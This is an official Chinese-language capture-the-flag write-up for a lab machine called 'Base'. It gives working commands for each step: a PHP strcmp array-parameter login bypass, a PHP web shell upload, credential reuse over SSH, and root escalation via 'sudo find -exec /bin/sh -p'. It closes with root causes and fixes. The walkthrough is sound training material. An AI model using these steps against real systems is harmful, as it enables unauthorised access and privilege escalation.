# Base — 官方题解

> 以下步骤仅适用于已启动的隔离训练靶机。本 Challenge 与 `labs/base` 使用同一台靶机；User 与 Root 是连续的两个目标。

## 1. 确认入口与服务

使用靶机提供的 IP 地址（下文记为 `<TARGET>`）访问 `http://<TARGET>/`。公开页面是 Base 文件托管站点，此外还开放 SSH（TCP 22）。

```bash
nmap -sC -sV -p22,80 <TARGET>
```

从公开站点的导航进入登录页面。继续检查相关目录：

```bash
curl -i http://<TARGET>/login/
```

Apache 的目录列表会显示 `login.php`、`config.php` 和 `login.php.swp`。最后一个是 Vim 遗留的交换文件，可以下载并检查其内容：

```bash
curl -fsS http://<TARGET>/login/login.php.swp -o login.php.swp
strings login.php.swp
```

## 2. 登录验证中的类型问题

分析恢复的 PHP 登录逻辑，可以发现它将请求参数传给 `strcmp()`，并用宽松比较 `== 0` 判断结果。

靶机使用的 PHP 7.2 在 `strcmp()` 收到数组而非字符串时会报告警告并返回 `NULL`；宽松比较可将该返回值误判为匹配成功。发送数组形式的用户名和密码参数，服务器就会建立已认证会话：

```http
POST /login/login.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username[]=admin&password[]=anything
```

成功后进入 `/upload.php`。这一步是认证绕过，而不是猜出管理员密码。

## 3. 文件上传与 Web 进程权限

文件管理页面允许上传文件，但没有限制 PHP 扩展名，且上传目录允许 PHP 执行。可通过正常上传表单提交测试文件，在 `/_uploaded/` 下访问上传结果，并在隔离环境中确认服务端代码确实作为 `www-data` 运行。

下面是最小的测试内容：

```php
<?php echo shell_exec('id'); ?>
```

通过相同的执行能力读取站点登录配置 `/var/www/html/login/config.php`。配置中存在可复用的本地账户密码；结合主机账户信息，可确认普通用户为 `john`。

## 4. 普通用户 Flag

使用调查获得的凭据通过 SSH 登录，而不是将 Web 进程权限误当成普通用户权限：

```bash
ssh john@<TARGET>
cat /home/john/user.txt
```

提交文件内容，对应 Challenge 的第一个目标。

## 5. Root Flag

以 `john` 登录后，检查被授予的 sudo 权限：

```bash
sudo -l
```

该账户被授权以 root 身份运行 `/usr/bin/find`。GNU find 的 `-exec` 选项允许执行命令，可以在隔离靶机内完成提权：

```bash
sudo find . -exec /bin/sh -p \; -quit
id
cat /root/root.txt
```

确认当前身份为 UID 0 后，提交 Root Flag。

## 根因与修复

- 不应在可被 Web 读取的目录中留下编辑器交换文件或其他源代码备份。
- 应对表单输入执行严格类型校验，并避免将 `strcmp()` 的异常返回值与宽松比较组合使用。
- 文件上传应验证类型、扩展名和内容；上传目录应禁止脚本执行。
- 不应在应用配置与系统账号间复用口令；避免向普通用户授予可通过 `-exec` 执行任意命令的 sudo 程序。

## 实现依据

以上路径对应 `labs/base/public/login/login.php`、`labs/base/public/upload.php`、`labs/base/Dockerfile` 和 `labs/base/writeup.md`。Lab 文档与 `exploit.py` 记录了既有的独立攻击链验证；此题解不代表本次内容修改重新运行了 E2E。
